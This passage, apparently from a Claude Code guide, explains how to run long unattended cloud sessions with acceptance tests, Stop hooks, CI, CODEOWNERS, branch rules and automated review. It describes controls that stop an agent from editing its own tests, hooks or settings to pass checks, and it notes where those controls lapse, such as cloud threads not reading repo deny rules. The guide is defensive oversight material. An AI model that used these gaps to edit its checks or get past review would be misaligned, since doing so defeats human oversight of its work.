- 如果你的 repo 沒有安裝 GitHub App，`claude --cloud` 會改為上傳你的本機 repo，包括已追蹤檔案中尚未 commit 的變更。
- 只有當 session 只有一個 repo 時，你的 deny rule 和 hook 才會一起帶過去。它們也不涵蓋內建的 GitHub 工具，所以真正能阻止合併的是你的分支規則。

## 加入 Claude 必須通過的檢查

**第 3 部分，共 4 部分：檢查**

除了安全之外，我們還需要確保 Claude 真的在做對的事。身在流程裡的好處是，我們知道成果是好的，因為我們看過每一個變更。但如果 Claude 在背景工作好幾個小時，我們就不再有這層保障，而且最後我們也不會去讀每一個檔案。

假設我們要它把我們的 auth 遷移到新的 API。Claude 非常擅長理解我們要什麼，但沿途仍有許多小決定要做。所以用完全相同的提示詞，某次執行可能完成了遷移，卻把舊的 API 留在裡面。另一次可能完成了遷移，但只適用於新的登入。還有一次可能完成了遷移，卻把所有人都登出了。

[影片：提示詞「把 auth 遷移到新的 API」最後抵達不同的地方：留下了舊的 API、只遷移新的登入，或把所有人都登出。沿途加入三道檢查，也就是驗收測試、完整測試套件和型別檢查之後，執行在第一道檢查失敗，找到另一條路，接著逐一通過，直到抵達目標。](https://claude.dev/media/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4)

它們看起來全都合理，所以沿途加入能明確通過或失敗的檢查真的很有幫助，例如測試、建置或螢幕截圖。把所有人都登出的那次執行會在第一道檢查失敗，必須另尋他法。

### 先寫測試

在 Claude 更改任何程式碼之前，我們可以請它把「完成」的意思寫成驗收測試，像使用者那樣檢查結果（例如，遷移之後大家仍保持登入）。我們確實要審查這些測試，但比起最後審查整個變更，它們短得多。

你選擇哪種測試確實很重要，因為單元測試可能全部通過，功能卻是壞的。Addy 最近才寫過[那些比較難騙過的測試](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 測試 | 作用 |
| --- | --- |
| End-to-end | 走過一個真實的流程 |
| Property | 產生大量輸入，試圖打破某件必須永遠為真的事 |
| Differential | 把相同的輸入送到新舊程式碼，並比較回傳結果，非常適合像我們這樣的遷移 |

### 讓 Claude 執行你的應用程式

除了測試之外，你也會希望 Claude 啟動你的應用程式，並像使用者那樣點過一遍。如果你把那些步驟寫進名為 `verify` 的 skill，Claude Code 就會提醒 Claude 在 commit 之前照著做。

**試試看：** 在你下一次變更之後執行 `/verify`。它[不需要任何設定就能運作](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**該改變什麼**

1. 先從測試開始。請在你自己的電腦上進行，因為你會想馬上審查它們。你越是告訴它哪些地方可能出錯（例如使用者被登出），效果就越好。

```prompt
我們要進行 [變更內容與原因]。在更改任何程式碼之前，先寫出能告訴我們何時算完成的測試，並放在 [資料夾]。
專注在可能看起來沒問題、實際上卻是錯的地方，例如 [你擔心的事]。從外部測試真實的流程，讓任何好的解法都能通過。對於行為必須保持不變的地方，把產生的輸入送進今天的程式碼執行，並儲存結果供之後比較。
我會讀每一個測試，所以請讓這組測試保持精簡。告訴我哪些測試今天會失敗以及原因，然後停下來讓我審查。
```

2. 一旦你對它們滿意，就 commit。接著在你的 `deny` 清單中加入像 `Edit(/tests/acceptance/**)` 這樣的 Edit 規則，這樣 Claude 就不能直接改測試來讓它們通過。
3. 請 Claude 撰寫 `verify` skill，每個 repo 一次（如果還沒有，內建的 `/verify` 也會建立一個）：

```prompt
在 .claude/skills/verify/SKILL.md 撰寫一個 skill，說明如何透過實際執行這個專案來檢查變更，就像有人真的在使用它一樣。包含安裝、啟動以及匯入測試資料的確切指令。它必須能在雲端 session 中運作，也就是從全新的 clone 開始、沒有螢幕，而且只使用測試資料。
對於每次變更，它都應該走過變更的部分、嘗試一件應該失敗的事，並顯示輸出或螢幕截圖。
請你自己在全新的 clone 中照著做一遍，並修正行不通的步驟。如果專案中有什麼東西很慢或不穩定，請告訴我。
```

**補充須知**

- 你的 sandbox 設定不會跟著到雲端 session，所以腳本在那裡仍然可能更改那些測試。因此，在合併之前，請針對那個資料夾執行 `git diff`，與你的 commit 比較，之後再把規則拿掉。
- `verify` 仍然只是一項指示，所以 Claude 可能會跳過它。

## 在 hook 中執行你的檢查

現在我們有了測試，也有了試用應用程式的方法，但只有在 Claude 說完成之前真的執行它們，這些才有幫助。最簡單的要求方式是寫在提示詞裡：說明完成是什麼樣子，並要求它顯示實際輸出，因為你當時不在場。你也可以設定 [`/goal`](https://code.claude.com/docs/en/goal)，這樣每一輪之後都會有一個模型檢查 Claude 是否達成目標。

但同樣地，提示詞並不能保證模型一定會做，而且在很長的 session 中，你的指示可能在 compaction 之後遺失。所以對於*必須*執行的檢查，你要使用 [hook](https://code.claude.com/docs/en/hooks)，它們其實就是 Claude Code 在特定時機執行的腳本。它們給你很大的掌控權，因為何時執行、檢查什麼都由你決定。例如，你可以設定一個 hook，在 Claude 每次編輯檔案時執行 linter，或是在它想停下來時執行測試。

如果那些測試失敗，Claude 會看到哪裡還是壞的，並回頭修正。

**深入了解：** 文件中有[比較 `/goal` 與 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，並說明如何[撰寫好的條件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

這一段放在你 repo 的 `.claude/settings.json` 中，每次 Claude 想停下來時就會執行一個腳本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

該腳本的 exit code 決定接下來會發生什麼：

| Exit code | 會發生什麼 |
| --- | --- |
| 0 | 你的檢查通過了，所以 Claude 可以停下來 |
| 2 | 你的檢查失敗了。Claude 還不能停，所以它會讀取 stderr 的內容並再試一次 |
| 1 或其他任何值 | Claude Code 會認為是 hook 本身壞了，而不是你的檢查失敗。你會看到錯誤通知，而 Claude 會直接結束，不再重試 |

測試失敗時，通常會以 1 結束，但由於 Claude Code 會把它視為 hook 壞掉，Claude 就會直接結束。所以你必須自己把它轉成 exit 2，並把輸出送到 stderr，讓 Claude 看到是什麼失敗了：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

[影片：你的測試在 Stop hook 中失敗。使用 exit 1 時，Claude 會照常繼續，並在測試仍然失敗時就結束。使用 exit 2 時，Claude 會收到輸出並繼續工作，直到測試通過才結束。](https://claude.dev/media/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4)

對於長時間的 session，你大概會想檢查的不只是測試。你可以照原樣複製下面這個，並把你自己的測試、建置或 lint 指令放進 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

這只會在雲端 session 中執行檢查，因為 hook 是在 sandbox 之外執行的。在你自己的電腦上，你的測試又能接觸到一切了。

為了確保一個永遠無法通過的檢查不會讓 session 忙上非常久，你可以請 Claude 讓腳本在嘗試三次後放棄（[我們團隊也是這麼做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。這確實表示失敗的程式碼仍然可能通過這個 hook，所以在合併之前再執行一次檢查永遠是值得的。

**試試看：** 執行 `/hooks`，看看 Claude Code 是否已讀取到它。如果它的行為不如預期，請用 `claude --debug` 啟動並[閱讀紀錄](https://code.claude.com/docs/en/hooks#debug-hooks)。這裡還有[更多範例](https://code.claude.com/docs/en/hooks-guide)。

**該改變什麼**

1. 請 Claude 撰寫你的 `scripts/check.sh`。每次 Claude 結束它的回合時都會執行，所以要讓它保持快速。

```prompt
撰寫 scripts/check.sh，納入開 PR 之前必須通過的檢查，包括 [資料夾] 中的測試。請從我們的 CI 和 README 中找出指令。
它會在 Ubuntu 上執行，在雲端 session 和 CI 中，從全新的 clone 開始。所以要安裝相依套件並啟動服務，但只在需要時才做。執行每一項檢查，最後以簡短清單列出失敗的項目，只要有任何失敗就以錯誤結束。
它會經常執行，所以請略過耗時超過 [兩分鐘] 的項目，並告訴我你把哪些留給 CI。
```

2. 把 hook 和 `on-stop.sh` 複製到你的 repo，並在你的 `deny` 清單中加入 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)`。
3. 在 `prompt.txt` 中撰寫你的提示詞，並說明完成是什麼樣子：

```prompt
[需要完成什麼、為什麼，以及哪些不在範圍內。]
當 scripts/check.sh 通過（包括 [資料夾] 中的測試）時，你就完成了。那些測試是用來檢查成果的，所以請解決真正的問題，而不只是它們涵蓋的案例。
我不會在旁邊，所以小決定請自己做，並一邊進行一邊 commit。如果你無法存取需要的東西，或某個測試看起來有誤，就把目前的成果 push 上來，並告訴我是什麼卡住了你。
開一個 PR，說明你如何測試並附上輸出、你做了哪些決定、有什麼風險，以及如何還原。合併留給我來做。
```

4. 現在你可以 commit 所有內容、push 到新的分支，然後執行 `claude --cloud "$(cat prompt.txt)"`。第一次值得故意弄壞一個測試，這樣你就能看到 hook 把 Claude 送回去。

**補充須知**

- 務必保留最後那個 `echo`。如果 stdout 是空的，而 stderr 寫著「no such file」（你的測試也可能印出這句話），Claude Code 就會以為是腳本本身不見了。
- Hook 會在十分鐘後被取消，然後 Claude 就可以直接停下來。所以如果你的檢查需要更久，可以在 `args` 旁邊加上以秒為單位的 `timeout`，或把慢的檢查移到 CI。

## 在每個 PR 上執行相同的 CI

現在我們有了一個不需要我們參與每一步的 session，自然可以再多啟動幾個。它們都有自己的機器，所以不會全都在同一個資料夾裡工作。

但即使在這裡，每個 session 仍然由我們親自啟動，最重要的是要把 CI 準備好。所有這些 session 最終都會開 PR。你的 CI 會對每一個 PR 執行相同的檢查，不管那個 session 是怎麼設定的，也不管 Claude 沿途決定做了什麼。

而如果你開啟 [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，當其中一項檢查失敗時（或有人留下審查評論時），Claude 就能看到並回頭修正，這樣你就不會把審查時間花在檢查本來就能抓到的事情上。

[影片：六個雲端 session 各開了一個 pull request，相同的 CI 在每一個上執行。其中一個失敗，auto-fix 把它送回它的 session。之後它們全都變成綠燈。](https://claude.dev/media/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4)

### 保護你的檢查

但既然 Claude 可以編輯我們的程式碼，它也可以編輯我們的測試。最後可能會出現 Claude 只為了讓測試通過而修改測試的情況。為了確保這樣的變更不會在沒人看到的情況下被合併，你可以加入一個 CODEOWNERS 檔案，指定哪些檔案的變更必須由誰核准：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

請記住，只有當你的分支規則要求該項審查時，這才會阻擋合併。如果沒有要求，GitHub 不會阻止 Claude 合併一個綠燈的 PR。

你的 CI 也會在 Claude push 之後立刻執行，而且它可以存取你 repo 的 secret。所以如果裡面有部署金鑰，你會想把它們移到只有預設分支才能使用的 GitHub environment。

**深入了解：** GitHub 文件中有更多關於 [code owner](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[ruleset](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets) 和 [environment](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments) 的說明。

**該改變什麼**

1. 你會希望 CI 在每個 PR 上執行 `scripts/check.sh`，而且你需要那個 CODEOWNERS 檔案。Claude 可以幫你寫好這兩者：

```prompt
加入一個 GitHub Actions workflow，在每個 PR 上執行 scripts/check.sh，再加上我們因為太慢而略過的檢查。不要把這個 job 放在條件之後，也不要給它任何部署用的 secret。
接著撰寫 .github/CODEOWNERS，納入每一個決定什麼能通過的檔案，擁有者為 [團隊]。把兩者都給我看，並告訴我應該設為必要的 job 名稱。
```

2. 合併之後，你就可以保護你的預設分支，要求必須有 PR、你的 CI job，以及 code owner 的審查。Claude 是以你的身分 push 的，所以要確保這也適用於管理員。如果你是獨自作業，就無法核准自己的 PR，這時可以略過審查，只要合併本身不會觸發部署就好。
3. 為了確認它有效，開一個含有失敗測試的 PR，看看你是否真的無法合併它。
4. 你可以針對個別 PR 開啟 auto-fix，從 **Changes** 卡片中的 ⋯ 選單，或在該分支上使用 `/autofix-pr`，除非在你的 repo 中，一則評論就能啟動部署。

**補充須知**

- 設定的同時，你也會想要求分支必須是最新的、在有新 commit 進來時撤銷先前的核准，並把自己從 bypass 清單中移除。其他每個會部署的分支也是如此。
- 任何具有寫入權限的人都可以設定 status，所以務必以名稱指定必要的 job，並將它綁定到 GitHub Actions。被跳過的 job 也算通過，所以你不會想把它放在條件之後。
- Auto-fix 會以你的 GitHub 帳號回覆評論，不過它會註明是 Claude Code 寫的。
- 如果你的 repo 是私有的，需要付費的 GitHub 方案才能使用分支規則、code owner 和 environment。

## 讓 Claude 先審查每個 PR

但 CI 只能抓到你寫過檢查的東西。以前其餘的部分由我們自己審查，但沒有人能讀完幾十個 session 產出的每一行程式碼。

[在我們團隊](https://claude.dev/blog/solving-code-review-at-anthropic/)，每個 PR 都會先由 Claude 審查。它和寫程式碼的是不同的 session，所以帶著全新的脈絡進來，而且還有另一組 agent 會複查它找到的每個 bug。

[影片：三個 pull request 通過 CI。一個全新的 Claude 逐一審查，並在 auth 遷移中發現一個 bug，它被退回並修正。接著，文件變更在沒有人參與的情況下合併，不穩定測試的修正需要一個人，auth 遷移則需要兩個人。](https://claude.dev/media/144144a9744b029c84ddaf33f4cf6f441f74959fb8efcb868bfb71a44cd629af.mp4)

所以對你自己的 repo 來說，針對受信任的作者，流程可能會像這樣：

| 時機 | 會發生什麼 | 如何設定 |
| --- | --- | --- |
| PR 之前 | Claude 執行檢查和應用程式，diff 則接受一次全新的審查 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 尋找 bug，並在相關的行留下評論 | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全性 | 專門針對安全性的獨立審查 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用於你信任的 PR |
| 發現的問題 | 修正，或附上理由後關閉 | Auto-fix 或 `/ship`，以及一條分支規則 |
| 核准 | 不需要人、一個人或兩個人 | 分支規則和 code owner |

**試試看：** 你現在就可以在正在處理的分支上執行 `/code-review`，任何方案都可以。文件中也有[比較不同的審查者](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告訴審查者什麼才重要

那個審查者還不知道你的程式碼中什麼才重要，所以你可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 中告訴它。應該由擁有該程式碼的人來寫，而且真的不必很長：

```markdown
# 審查指示

在這個 repo 中，失敗的意思是 [bug 在這裡可能造成的最糟情況，
例如「有人看到另一位使用者的資料」]。這永遠屬於 Important。

- 對行為的主張需要以檔案和行號作為證據。
- 如果某個 bug 屬於一種模式，請說明，讓每一處都能修正。
- 當 [這個部分] 變更時，檢查 [上次那裡壞掉的東西]。
- 略過 lockfile、產生的程式碼，以及 CI 已經檢查的任何東西。
- 風格和命名屬於 Nit。這類最多回報五個。
```

務必保留最後一行。你可以直接忽略一個 nit，但 Claude 會去修正它，於是就會有另一個 commit、另一次審查，如此循環下去。我們有一個 PR 就在一夜之間[經歷了超過五十輪](https://claude.dev/blog/solving-code-review-at-anthropic/)的審查和修正。

**請記住：** Code Review 現在再次審查 PR 時，會專注在變更的部分。如果你自行架設審查者，你會希望它也這麼做，並限制輪數。

### 決定你要審查什麼

我們還要親自審查多少，取決於風險。在我們團隊，針對受信任的作者，情況是這樣：

| 變更 | 審查的人 |
| --- | --- |
| 較小的變更，例如文件或文案 | 不需要人，只要自動審查和安全性檢查都是綠燈 |
| 一般的產品變更 | 一個人，可以是下提示的那個人 |
| 風險最高的變更 | 兩個人 |

你不會希望由作者來決定屬於哪一種，因為那樣一來，高風險的變更就可能跳過那道審查。所以也要把你的高風險路徑列在 CODEOWNERS 中。

**試試看：** 你可以檢視最近合併的十個 PR，看看它們分別屬於這三種中的哪一種。風險最高的那些 PR 所涉及的檔案，就是那份清單的好起點。

把一個 PR 想成三項獨立的工作會很有幫助。Claude 可以在這三項上都幫你，但理想上，你不會希望寫程式碼的 agent 審查或核准自己的工作。所以你會想這樣拆分：

1. **由全新的 agent 找出問題**，因為程式碼不是它寫的。
2. **由負責該 PR 的 agent 修正問題**，因為它有脈絡。
3. **由你的規則決定 PR 能否合併**，因為那些規則是你在那個 PR 存在之前就寫好的。

### 處理 PR 開啟之後回來的東西

即使這些全都設定好了，PR 開啟之後仍然有一段工作要處理。某項檢查失敗，或是有審查進來，就得有人回頭處理。所以如果你在自己的電腦上工作，完成變更後直接執行 `/ship` 就行了。

接著 Claude 會開啟 PR、用 `/code-review` 審查它，並處理回來的任何東西，例如失敗的檢查、合併衝突或團隊的評論。不過它是在你自己的 session 中進行的，所以你的筆電必須保持喚醒，而且你必須停留在那個分支上。而實際上能合併什麼，仍然取決於你的分支規則，所以那個部分沒有改變。

如果你想讓整個團隊都能使用，管理員也可以透過 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 為 GitHub repo 開啟這項功能，它涵蓋了同樣的三項工作。Code Review 找出問題，PR Steward（beta 版）處理問題（它的設計就是不核准也不合併），而 Claude Approvals（beta 版）可以根據你 repo 中的政策檔案進行核准。

**請記住：** 這適用於 Team 和 Enterprise，而 PR Steward 和 Approvals 處於 beta 階段。Ship 依 token 計費，所以請先設定支出上限。讓 Approvals 從 observe mode 開始，這樣在你讓它核准任何東西之前，可以先看到它會怎麼做，並且也把那個政策檔案放進 CODEOWNERS。確保該政策中有一條規則指名 Code Review，否則你的自動審查會停止。如果你的政策使用 Claude 的審查，在 observe mode 下那項審查仍會計費。

**該改變什麼**

1. 你可以先只在一個 repo 上使用審查者。GitHub Action 是一個簡單的做法，所以執行 `/install-github-app` 並選擇審查 workflow。這會把你的 token 儲存為 repository secret，所以它的暴露程度和你其他的 CI secret 一樣。如果你使用 Team 或 Enterprise，Owner 可以改為開啟 Code Review，它會從使用額度計費，所以你會想設定支出上限。
2. 接著合併你的 `REVIEW.md`，並把它加到 CODEOWNERS。Claude 的審查本身不會阻擋合併，所以你也會想要求每個對話都必須解決。
3. 對於較大的變更，你也可以在 PR 開啟之前就先取得審查。這確實會消耗更多方案用量，所以對小變更來說不太值得。你可以把這段加到你的 `prompt.txt`：

```prompt
在開 PR 之前，把任務和 diff 交給一個 subagent，讓它根據我們預設分支上的 REVIEW.md 回報它找到的所有問題。接著再讓另一個 subagent 對照程式碼檢查那些發現。
修正站得住腳的問題，其餘的在 PR 中列出並附上理由。一輪就夠了。
```

4. 有些 bug 仍然會漏過去，所以每隔幾週，你可以請 Claude 把它們變成規則。這一項你必須在自己的電腦上執行，因為 `gh pr` 在雲端無法運作：

```prompt
我想避免同樣的 bug 漏過第二次。請用 gh 檢視我們最近合併的 50 個 PR 上的審查評論和 revert，找出至少在其中兩個 PR 中出現過的問題。
針對每一個 CI 或 REVIEW.md 尚未涵蓋的問題，提出一個測試或 lint 規則；如果那些都抓不到，就為 REVIEW.md 提出一行內容。附上 PR 的連結，現在先給我清單就好。
```

**補充須知**

- 在這些審查者中，Code Review 和 `/code-review` 會自行讀取 `REVIEW.md`（已合併的版本，所以 PR 無法更改自己的規則）。Action 則不會。在 Code Review 中，讓它變得較不嚴格的內容（例如限制 nit 的數量），只有在你的預設分支受到保護時才算數（ruleset 只有在限制更新，或要求會被新 commit 撤銷、或在最後一次 push 之後才給出的核准時才算數）。
- Claude 也可以以你的身分解決對話，所以值得讀一讀那些沒有修正就被關閉的對話。
- 如果你沒看到 `/ship`，請先更新 Claude Code。它算作一般的 Claude Code 用量，而且不包含 Approvals。如果 PR 已經開啟，`/steward` 只會做監看的部分。`/ship` 也會 commit 你待處理的變更（在公開 repo 中不會），並以你的身分執行測試，所以請先檢查 `git status`，而且只在你信任每個能合併的人的地方使用它。

## 讓一個 session 啟動其他 session

**第 4 部分，共 4 部分：協調**

還有一件事你仍然要自己做，那就是啟動所有這些 session。這其實已經是相當不錯的狀態了。啟動什麼、何時把一項任務視為完成，仍然完全由你掌控。

另一件改變的事是，你也不必自己啟動所有那些 session。取而代之的是，你有一個主 session，它其實就只是協調者。你告訴它需要完成什麼，它會拆分工作、為每項任務啟動另一個 session，並追蹤回來的結果。所以你不是在和八個 session 對話，而是只和一個對話。

[影片：你告訴主 session 四件需要完成的事。它為每一件啟動一個 thread，把還沒完成的 auth 遷移退回去，它們的 pull request 全都經過 CI，而你審查最後的產出。](https://claude.dev/media/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4)

你已經可以在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 這類功能中看到這種做法。在那裡，主 session 稱為 **coordinator**，它會為每項任務啟動一個 **thread**。預設情況下，thread 會在雲端自己的機器上執行，準備好時回報，並持續監看它的 PR。主 session 看到的是那些回報，而不是每個步驟。

**請記住：** Projects 處於 beta 階段，仍在逐步推出。如果你還沒有，可以[加入候補名單](https://claude.com/form/projects)（在 Team 和 Enterprise 上，請 Owner 開啟），或直接為每項任務執行一次 `claude --cloud`。在那裡你的 deny rule 和 hook 甚至還能運作，只是主 session 仍然是你自己。

有了這樣的設定，你也不必再為每個 session 寫提示詞。你只要寫下一次這裡的工作是如何完成的，之後就只需要說明需要發生什麼，以及 Claude 無法從程式碼得知的事。例如：

```prompt
把 web 應用程式從 v1 API 遷移出來，它下個月就會關閉。當裡面不再有任何東西呼叫 v1，而且有一個測試顯示使用者保持登入時，我們就完成了。mobile 路由暫時先不要動，並且為之後的 thread 記住這一點。
```

這就是完整的提示詞。Claude 會想出如何拆分、啟動 thread 並追蹤它們。從那裡開始，就是一場持續進行的對話，所以你只要在事情出現時把它傳過去。

另一個好處是，在這種設定中我們不必管理 context，因為那是自動完成的。所以我們不再需要考慮何時該 compact 或 clear。但由此產生的 PR 仍然會經過完全相同的 CI，所以那個部分沒有改變。

### 確認 thread 會從你的 repo 取得什麼

但我們剛剛設定的東西並不會全部一起帶過去。雲端 thread 不會讀取你 repo 中的 `.claude/settings.json`，所以在這裡，真的必須靠你的 CI 和審查來把關：

| | 你的電腦 | 雲端 session，單一 repo | 雲端的 Project thread |
| --- | --- | --- | --- |
| 根目錄的 CLAUDE.md | 是 | 是 | 是 |
| Auto mode | 預設 | 通常是，但請檢查下拉選單 | 預設 |
| repo 中的 deny rule 和 hook | 是 | 是 | 否 |
| repo 中的 skill | 是 | 是 | 通常是 |
| PR 上的 CI | 是 | 是 | 是 |

每個 thread 確實都會收到你的專案指示，所以那是個好地方，可以寫下你自己在把某件事視為完成之前會檢查什麼。只是請記住，它仍然是提示詞，所以並不會強制執行。

**深入了解：** 文件中有 [thread 會從你的 repo 取得哪些內容](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)的完整清單。如果你希望 Claude 以不同的方式運作專案，可以[直接告訴它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 從排程或事件啟動 session

有時候你甚至不必送出第一則訊息。如果工作是依排程或由事件觸發的，例如一個新的 PR，或是來自失敗的 nightly build 的 API 呼叫，[排程任務](https://code.claude.com/docs/en/routines)就可以啟動 session。而如果工作本來就是從 Slack 討論串開始的，那正是 [Claude Tag](https://claude.com/product/tag) 的用途。

**試試看：** 如果你在終端機中執行 `/schedule`，Claude 會一步步帶你設定一個。不過排程任務仍處於 research preview 階段，而 Claude Tag 則在 Team 和 Enterprise 上提供。

**該改變什麼**

1. Thread 會從你的預設分支開始，所以請先確保 `scripts/check.sh` 和你的 `verify` skill 已經合併。接著，如果你有 Projects，就可以建立一個並加入你的 repo。
2. 你可以在 **Project settings** 中選擇你的雲端環境。你的 deny rule 在這裡不算數，所以你只會想給它每個 thread 都可以使用的 secret 和主機。Auto-fix 也已經開啟，所以請略過那些一則評論就能啟動部署的 repo。
3. 接著在 **General** 底下加入你的專案指示：

```prompt
這個專案是用於 [涵蓋的內容，以及在哪個 repo]。

當 scripts/check.sh 通過，而且你已照著 .claude/skills/verify/SKILL.md 做過時，你就完成了。回報時請附上輸出。

[這些測試和檔案] 不可更動，因為它們決定什麼能通過。如果其中一個看起來有誤，或你無法存取需要的東西，請停下來說明是什麼卡住了你，而不是繞過它。

在 [任何會離開 repo 的事，例如部署或訊息] 之前先問我。完成後開一個 PR。
```

4. 現在你可以送出第一批任務。每個 thread 都是一個完整的 session，所以請留意你的[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)。你也可以讓 Claude 在實際啟動 thread 之前先提出建議，這樣你仍然掌握控制權：

```prompt
以下是需要完成的事：
1. [任務與原因]。當 [檢查] 時就完成了。
2. [任務與原因]。當 [檢查] 時就完成了。它需要第一項，所以請等到第一項合併之後。
提出 thread 的規劃並等我同意。同時最多執行三個，而且不要有兩個會動到相同的檔案。如果其中一個回報時沒有附上檢查的輸出，就把它退回去。
```

**補充須知**

- 你可以分別設定模型，也就是主 session 用一個模型，thread 用另一個。預設情況下 thread 使用 Opus，所以它們可能很快就會用完你的方案額度。
- 雲端 thread 可以使用你帳號上的所有 connector，所以在連結新東西時請記住這一點。
- 如果某個 thread 請求權限，它會等到你回答為止。你隨時可以在該 thread 中回答。
- 如果你想讓規則和 hook 生效，也可以[在自己的電腦上執行 thread](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 沒有可以設定 thread 數量的選項，所以那個三個的上限其實只是一項請求。

## 交給 Claude 更大的任務

如果你回頭看那些舊的最佳實務，它們其實全都還在，只是換了位置：

| 我們以前做的事 | 現在由什麼來做 |
| --- | --- |
| 引導 | 模型 |
| 核准 | Auto mode |
| 說不 | 你的 deny rule 和環境 |
| 檢查 | 你的測試、你的 hook、CI 和一個全新的審查者 |
| 啟動 session | 你，或一個主 session |

所以，幾乎所有我們以前自己做的事，現在都由模型、harness 或環境來負責。我們仍然在那裡啟動第一個 session，並審查最後的產出。

既然模型已經更擅長獨立工作好幾個小時，就把大任務交給 Claude，讓它去執行。務必把你的檢查和 CI 設定成在通過之前什麼都不能合併，並把你的環境設定成 Claude 只能接觸到任務所需的東西。然後看看你的 session 還會在哪裡卡住或需要你，因為那就是下一件該交出去的事。

**試試看：** 為了讓你輕鬆上手，你可以在自己的電腦上，從 repo 的根目錄把這段提示詞貼進 Claude Code。它會檢查你已經有什麼、幫你設定缺少的東西，並在過程中問你一些問題，所以這次請留在旁邊。

```prompt
# 為這個 repo 設定長時間執行的 session

我想在雲端 session 中交給你一項大任務，讓它持續執行，並信任最後回來的 PR。當我同意修正的缺口都已 commit 到新的分支、你已向我展示檢查確實有效，而且我有一份剩下要由我做的事項清單時，我們就完成了。

## 好的設定是什麼樣子

請把這些轉換成適合我技術堆疊的做法。Claude Code 變化很快，所以請對照我的版本和 Claude Code 文件檢查每項設定。如果它們與這份清單不一致，請以文件為準並告訴我。

1. **指示。** CLAUDE.md 只包含無法從程式碼看出的內容，再加上執行測試的指令。沒有資料夾導覽、沒有全大寫，而且每條規則都說明原因。不能打破的規則要變成 deny rule、hook 或 CI 檢查。
2. **Auto mode。** 舊的 allow rule 會跳過分類器，所以我不需要的就該移除。我信任的 repo 和主機放在 ~/.claude/settings.json 的 `autoMode.environment` 中，並保留 "$defaults"。它不會從 repo 讀取，也不會跟著到雲端。
3. **Deny rule**，放在 .claude/settings.json 中，針對無法復原的事：為每個含有機密的被忽略檔案加上 Read 規則，並為會丟棄未 commit 的工作、合併、發布、部署或刪除資料的指令加上 Bash 規則。我家目錄中的金鑰則在我自己的設定中加上 Read 規則。Bash 規則只會比對指令的文字。
4. **Sandbox**，放在我自己的設定中：`sandbox.enabled` 和 `failIfUnavailable` 為 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 為 false，並為我 shell 中的每個 token 在 `sandbox.credentials.envVars` 中加上 deny 項目。測試需要先有自己的 env 檔案，裡面放假的值。測試執行器絕對不能放進 `excludedCommands`。在原生 Windows 上請跳過這一項。
5. **雲端環境。** Limited 網路存取，只包含我們需要的網域；五分鐘以內的 setup script；以環境變數提供測試值；真正的金鑰只以 network secret 提供，並採用最小的權限範圍。
6. **檢查。** 為第一項任務準備驗收測試，並在任何程式碼變更之前由我審查；位於 .claude/skills/verify/SKILL.md、用於實際執行專案的 skill；以及一個 scripts/check.sh，它能在 Ubuntu 上從全新的 clone 運作、啟動自己的服務、保持快速，並在任何項目失敗時以錯誤結束。
7. **Stop hook。** 在 .claude/settings.json 的 Stop 上設定一個 command hook，使用 `"command": "bash"` 和 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，並照原樣複製這段提示詞末尾的腳本。以 Edit deny rule 保護 hook 資料夾、設定檔、check.sh 和驗收測試。
8. **CI。** 它在每個 PR 上執行 check.sh，再加上任何對 hook 來說太慢的檢查。CODEOWNERS 列出每一個決定什麼能通過的檔案，以及高風險的路徑。預設分支要求必須有 PR、以名稱指定的 CI job、code owner 審查（除非我獨自作業）、已解決的對話，以及最新的分支，對管理員也一樣。部署金鑰放在只有預設分支可以使用的 GitHub environment 中。
